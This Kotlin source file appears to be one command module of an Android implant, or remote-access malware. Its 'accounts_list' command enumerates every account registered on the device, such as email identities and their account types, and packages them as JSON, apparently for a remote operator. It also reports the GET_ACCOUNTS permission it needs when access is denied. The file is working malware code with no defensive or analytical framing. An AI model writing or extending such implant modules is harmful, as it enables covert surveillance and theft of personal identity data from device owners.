package com.platform.agent.modules

import android.accounts.AccountManager
import android.content.Context
import org.json.JSONArray
import org.json.JSONObject

object AccountsListModule : ImplantModule {
    override val commandName = "accounts_list"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        return try {
            val am = AccountManager.get(context)
            val typeFilter = params.optString("type", "").trim()
            val accounts = if (typeFilter.isEmpty()) am.accounts else am.getAccountsByType(typeFilter)
            val arr = JSONArray()
            for (a in accounts) {
                arr.put(JSONObject().put("name", a.name).put("type", a.type))
            }
            JSONObject().put("ok", true).put("count", arr.length()).put("accounts", arr)
        } catch (ex: SecurityException) {
            JSONObject().put("ok", false).put("error", "permission_denied").put("hint", "GET_ACCOUNTS")
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "accounts_failed")
        }
    }
}
